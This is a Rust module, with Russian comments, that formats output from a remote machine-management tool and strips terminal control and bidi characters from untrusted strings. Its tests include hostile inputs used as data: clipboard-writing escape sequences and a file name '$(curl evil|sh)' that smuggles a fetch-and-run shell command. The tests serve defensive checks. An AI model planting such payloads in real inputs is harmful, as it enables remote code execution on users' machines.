//! Вывод для человека.

use serde_json::Value;

/// Управляющие символы из чужих строк могли бы управлять терминалом.
pub fn clean(s: &str) -> String {
    let hidden = |c: char| {
        c.is_control()
            || matches!(c, '\u{200e}' | '\u{200f}' | '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}')
    };
    s.chars()
        .map(|c| if hidden(c) { '\u{fffd}' } else { c })
        .collect()
}

/// Вывод удалённой команды для терминала: остаются текст, переводы строк, табуляция и цвета.
/// Остальные последовательности меняли бы заголовок окна, буфер обмена и уже напечатанное.
pub fn terminal(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut colored = false;
    let mut rest = s;
    while let Some(c) = rest.chars().next() {
        let mut len = c.len_utf8();
        if let Some(color) = color_len(rest) {
            len = color;
            colored = true;
            out += &rest[..len];
        } else if matches!(c, '\n' | '\r' | '\t') {
            out.push(c);
        } else {
            out += &clean(&rest[..len]);
        }
        rest = &rest[len..];
    }
    if colored {
        // Чужой цвет, в том числе невидимый, не должен остаться на следующих строках.
        out += "\x1b[0m";
    }
    out
}

/// Длина `ESC[…m` в начале строки.
fn color_len(s: &str) -> Option<usize> {
    let args = s.strip_prefix("\x1b[")?;
    let end = args.find(|c: char| !(c.is_ascii_digit() || c == ';' || c == ':'))?;
    args[end..].starts_with('m').then_some(end + 3)
}

/// Поле как текст: строка без кавычек, `null` пусто.
pub fn field(v: &Value, name: &str) -> String {
    match &v[name] {
        Value::Null => String::new(),
        Value::String(s) => clean(s),
        other => clean(&other.to_string()),
    }
}

/// JSON с отступами. serde_json экранирует не все управляющие символы.
fn pretty(v: &Value) -> String {
    let text = format!("{v:#}");
    text.lines().map(|l| clean(l) + "\n").collect()
}

pub fn size(n: u64) -> String {
    if n < 1024 {
        return format!("{n} Б");
    }
    let mut value = n as f64 / 1024.0;
    let mut unit = "КиБ";
    for next in ["МиБ", "ГиБ"] {
        if value >= 1024.0 {
            value /= 1024.0;
            unit = next;
        }
    }
    format!("{value:.1} {unit}")
}

/// Секунды Unix в `ГГГГ-ММ-ДД ЧЧ:ММ` по UTC.
fn time(at: u64) -> String {
    let (days, rest) = (at / 86_400, at % 86_400);
    // Алгоритм civil_from_days Говарда Хиннанта для дат после 1970 года.
    let z = days + 719_468;
    let era = z / 146_097;
    let doe = z % 146_097;
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let day = doy - (153 * mp + 2) / 5 + 1;
    let month = if mp < 10 { mp + 3 } else { mp - 9 };
    let year = yoe + era * 400 + u64::from(month <= 2);
    let (hour, minute) = (rest / 3600, rest % 3600 / 60);
    format!("{year:04}-{month:02}-{day:02} {hour:02}:{minute:02}")
}

fn when(v: &Value) -> String {
    // Дальше 9999 года формат теряет смысл.
    v.as_u64()
        .filter(|&t| t < 253_402_300_800)
        .map(time)
        .unwrap_or_default()
}

/// Столбцы по ширине содержимого.
fn table(list: &Value, head: &[&str], row: impl Fn(&Value) -> Vec<String>) -> String {
    let mut rows: Vec<Vec<String>> = vec![head.iter().map(|s| s.to_string()).collect()];
    rows.extend(list.as_array().into_iter().flatten().map(row));
    let widths: Vec<usize> = (0..head.len())
        .map(|i| {
            let cells = rows.iter().filter_map(|r| r.get(i));
            cells.map(|c| c.chars().count()).max().unwrap_or(0)
        })
        .collect();
    let mut out = String::new();
    for row in &rows {
        let cells = row.iter().zip(&widths).map(|(c, &w)| format!("{c:w$}"));
        out += cells.collect::<Vec<_>>().join("  ").trim_end();
        out.push('\n');
    }
    out
}

pub fn machines(v: &Value) -> String {
    let head = ["№", "ИМЯ", "СВЯЗЬ", "ОС", "АГЕНТ", "БЫЛА (UTC)"];
    table(&v["machines"], &head, |m| {
        let online = m["online"] == true;
        let seen = if online {
            String::new()
        } else {
            when(&m["last_seen"])
        };
        vec![
            field(m, "id"),
            field(m, "name"),
            if online { "есть" } else { "нет" }.into(),
            format!("{} {}", field(m, "os"), field(m, "arch")),
            field(m, "agent_version"),
            seen,
        ]
    })
}

pub fn result(module: &str, action: &str, t: &Value) -> String {
    let r = &t["result"];
    let mut text = match (module, action) {
        ("processes", "list") => {
            let head = ["PID", "ИМЯ", "ПАМЯТЬ", "ЦП, С", "ЗАПУЩЕН", "ПОЛЬЗОВАТЕЛЬ"];
            table(&r["processes"], &head, |p| {
                vec![
                    field(p, "pid"),
                    field(p, "name"),
                    size(p["memory"].as_u64().unwrap_or(0)),
                    (p["cpu_ms"].as_u64().unwrap_or(0) / 1000).to_string(),
                    // Как есть: это число нужно для processes.kill.
                    field(p, "started"),
                    field(p, "user"),
                ]
            })
        }
        ("files", "list") => {
            let head = ["ТИП", "РАЗМЕР", "ИЗМЕНЁН (UTC)", "ИМЯ"];
            table(&r["entries"], &head, |e| {
                let bytes = e["size"].as_u64().filter(|_| e["type"] == "file");
                vec![
                    field(e, "type"),
                    bytes.map(size).unwrap_or_default(),
                    when(&e["modified"]),
                    field(e, "name"),
                ]
            })
        }
        _ => return pretty(r),
    };
    if r["truncated"] == true {
        text += "список неполный";
        // Без готовой команды: имя придумала чужая машина, а подсказку скопируют в консоль.
        if (module, action) == ("files", "list") {
            text += ", дальше: ключ --after с последним именем из списка";
        }
        text.push('\n');
    }
    text
}

/// Итог `look`, `act` и `wait` без картинки.
pub fn screen(action: &str, r: &Value) -> String {
    let mut out = String::new();
    // Эту строку вставят в следующую команду: ничего, кроме её собственных знаков.
    if let Some(view) = r["view"].as_str() {
        let own = |c: char| c.is_ascii_digit() || matches!(c, ':' | ',' | '-');
        if view.chars().all(own) {
            out += &format!("view: {view}\n");
        } else {
            out += "view: модуль прислал неверную строку\n";
        }
    }
    if !r["width"].is_null() {
        let (width, height) = (field(r, "width"), field(r, "height"));
        out += &format!("размер: {width}x{height}\n");
    }
    if r["window"].is_object() {
        out += &format!("окно: «{}»\n", field(&r["window"], "title"));
        if r["window"]["elevated"] == true {
            out += "это окно администратора: ввод в него не дойдёт\n";
        }
    }
    if r["cursor"].is_object() {
        let (x, y) = (field(&r["cursor"], "x"), field(&r["cursor"], "y"));
        out += &format!("курсор: {x},{y}\n");
    }
    match action {
        "act" => {
            out += &format!("шагов: {} из {}\n", field(r, "done"), field(r, "total"));
            let s = &r["stopped"];
            if !s.is_null() {
                let code = field(s, "code");
                let why = match code.as_str() {
                    "wrong_window" => "активно другое окно",
                    "not_met" => "ожидаемого не случилось",
                    "user_active" => "за компьютером хозяин",
                    "stopped_by_user" => "хозяин нажал «Остановить»",
                    "elevated_window" => "активно окно администратора",
                    "screen_locked" => "экран заблокирован",
                    "secure_desktop" => "Windows просит разрешение (UAC)",
                    "view_changed" => "монитор изменился, нужен новый снимок",
                    _ => "незнакомая причина",
                };
                out += &format!("остановка на шаге {}: {why} ({code})\n", field(s, "step"));
            }
        }
        "wait" if r["met"] != true => out += "не дождались\n",
        _ => {}
    }
    out
}

pub fn task(t: &Value) -> String {
    let mut out = format!(
        "задача {}: {}.{} на машине {}, {}\n",
        field(t, "id"),
        field(t, "module"),
        field(t, "action"),
        field(t, "machine"),
        field(t, "state"),
    );
    if !t["exit_code"].is_null() {
        out += &format!("код выхода: {}\n", field(t, "exit_code"));
    }
    if !t["error"].is_null() {
        let e = &t["error"];
        out += &format!("ошибка: {} ({})\n", field(e, "message"), field(e, "code"));
    }
    if !t["result"].is_null() {
        out += &pretty(&t["result"]);
    }
    for (name, title) in [("stdout", "вывод"), ("stderr", "ошибки")] {
        let text = t[name].as_str().unwrap_or_default();
        if !text.is_empty() {
            out += &format!("--- {title}\n");
            out.extend(text.lines().map(|l| clean(l) + "\n"));
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn hostile_strings() {
        assert_eq!(
            clean("a\x1b[2Jb\u{202e}\n"),
            "a\u{fffd}[2Jb\u{fffd}\u{fffd}"
        );
        let v = json!({"machines": [{"id": 1, "name": "x\x1b]0;y\x07", "last_seen": u64::MAX}]});
        assert!(!machines(&v).contains('\x1b'));
        let t = json!({"stdout": "\x1b[31m", "result": {"a": "\u{9b}31m"}});
        assert!(!task(&t).contains(['\x1b', '\u{9b}']));
    }

    #[test]
    fn terminal_keeps_text_and_colors() {
        let plain = "привет\tмир\r\n";
        assert_eq!(terminal(plain), plain);
        let color = "\x1b[1;38:5:9mкрасный\x1b[m";
        assert_eq!(terminal(color), format!("{color}\x1b[0m"));
        for bad in [
            "\x1b]52;c;ZXZpbA==\x07",
            "\x1b]0;заголовок\x1b\\",
            "\x1b[2J",
            "\x1b[1;1H",
            "\x1b[?1049h",
            "\x1b[31",
            "\x1b",
            "\u{9b}2J",
            "\u{8}\u{7f}\u{0}",
            "\u{202e}",
        ] {
            let text = terminal(bad);
            assert_eq!(text, clean(bad), "{bad:?}");
            assert!(!text.contains(char::is_control), "{bad:?}");
        }
    }

    /// Имя, которое выполнилось бы при копировании подсказки.
    #[test]
    fn hint_has_no_foreign_name() {
        let entries = json!([{"name": "$(curl evil|sh)", "type": "file"}]);
        let t = json!({"result": {"truncated": true, "entries": entries}});
        let text = result("files", "list", &t);
        let hint = text.lines().last().unwrap();
        assert!(hint.contains("--after") && !hint.contains("evil"), "{hint}");
    }

    #[test]
    fn dates_and_sizes() {
        assert_eq!(time(0), "1970-01-01 00:00");
        assert_eq!(time(951_782_340), "2000-02-28 23:59");
        assert_eq!(time(951_782_400), "2000-02-29 00:00");
        assert_eq!(time(1_798_761_599), "2026-12-31 23:59");
        assert_eq!(size(1023), "1023 Б");
        assert_eq!(size(1536), "1.5 КиБ");
        assert_eq!(size(3 << 20), "3.0 МиБ");
        assert_eq!(size(5 << 40), "5120.0 ГиБ");
    }
}
